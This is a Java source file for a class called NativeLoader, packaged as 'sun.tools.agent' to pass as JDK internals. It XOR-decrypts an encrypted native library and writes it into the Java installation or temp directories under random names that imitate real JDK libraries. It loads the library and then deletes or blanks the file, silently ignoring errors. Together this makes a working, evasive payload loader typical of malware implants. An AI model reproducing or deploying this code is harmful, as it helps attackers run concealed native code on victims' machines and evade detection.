package sun.tools.agent;

import java.io.*;
import java.nio.file.*;
import java.util.Random;

public class NativeLoader {

    private static final byte[] XOR_KEY = {0x4E, 0x49, 0x45, 0x4E, 0x49};

    private static final String[] LIB_NAME_POOL = {
            "libj2ee", "libjdwp", "libmanagement", "libnet", "libnio",
            "libverify", "libzip", "libinstrument", "libjaas", "libawt",
            "libjfr", "libattach", "libdt_socket"
    };

    public static void loadFromMemory() throws Throwable {
        boolean loaded = loadFromResource("/resources/libbridge.enc");
        if (!loaded) {
            String externalPath = System.getProperty("lib.path");
            if (externalPath != null) {
                loadFromExternalFile(externalPath);
            } else {
                loadFromExternalFile("libbridge.so");
            }
        }
    }

    private static boolean loadFromResource(String resourcePath) {
        InputStream is = null;
        try {
            is = NativeLoader.class.getResourceAsStream(resourcePath);
            if (is == null) return false;
            ByteArrayOutputStream baos = new ByteArrayOutputStream();
            byte[] buf = new byte[8192];
            int n;
            while ((n = is.read(buf)) != -1) {
                baos.write(buf, 0, n);
            }
            byte[] encrypted = baos.toByteArray();
            byte[] libData = decrypt(encrypted);
            loadDecrypted(libData);
            return true;
        } catch (Throwable t) {
            return false;
        } finally {
            if (is != null) try { is.close(); } catch (Exception e) {}
        }
    }

    private static void loadFromExternalFile(String path) throws Throwable {
        Path libFile = Paths.get(path);
        if (!Files.exists(libFile)) {
            libFile = Paths.get("libbridge.so");
        }
        if (!Files.exists(libFile)) {
            throw new FileNotFoundException("找不到原生库: " + path);
        }
        byte[] libData = Files.readAllBytes(libFile);
        if (path.endsWith(".enc")) {
            libData = decrypt(libData);
        }
        loadDecrypted(libData);
    }

    private static byte[] decrypt(byte[] encrypted) {
        byte[] decrypted = new byte[encrypted.length];
        for (int i = 0; i < encrypted.length; i++) {
            decrypted[i] = (byte) (encrypted[i] ^ XOR_KEY[i % XOR_KEY.length]);
        }
        return decrypted;
    }

    private static void loadDecrypted(byte[] libData) throws Throwable {
        String osName = System.getProperty("os.name").toLowerCase();
        String libExt = osName.contains("win") ? ".dll" : ".so";
        Random rnd = new Random();
        String libBase = LIB_NAME_POOL[rnd.nextInt(LIB_NAME_POOL.length)];
        String libName = libBase + System.nanoTime() + libExt;

        String javaHome = System.getProperty("java.home");
        String[] candidatePaths = {
                javaHome + "/lib/ext/" + libName,
                javaHome + "/lib/" + libName,
                System.getProperty("java.io.tmpdir") + "/" + libName,
                "/var/tmp/" + libName
        };

        Path libPath = null;
        for (String candidate : candidatePaths) {
            try {
                Path p = Paths.get(candidate);
                Files.createDirectories(p.getParent());
                Files.write(p, libData);
                libPath = p;
                break;
            } catch (Throwable t) {
            }
        }

        if (libPath == null) {
            throw new IOException("无法写入临时库文件");
        }

        System.load(libPath.toString());

        try {
            Files.delete(libPath);
        } catch (Throwable t) {
            try {
                java.io.FileOutputStream fos = new java.io.FileOutputStream(libPath.toFile());
                fos.write(new byte[0]);
                fos.close();
            } catch (Throwable ignored) {}
            libPath.toFile().deleteOnExit();
        }
    }
}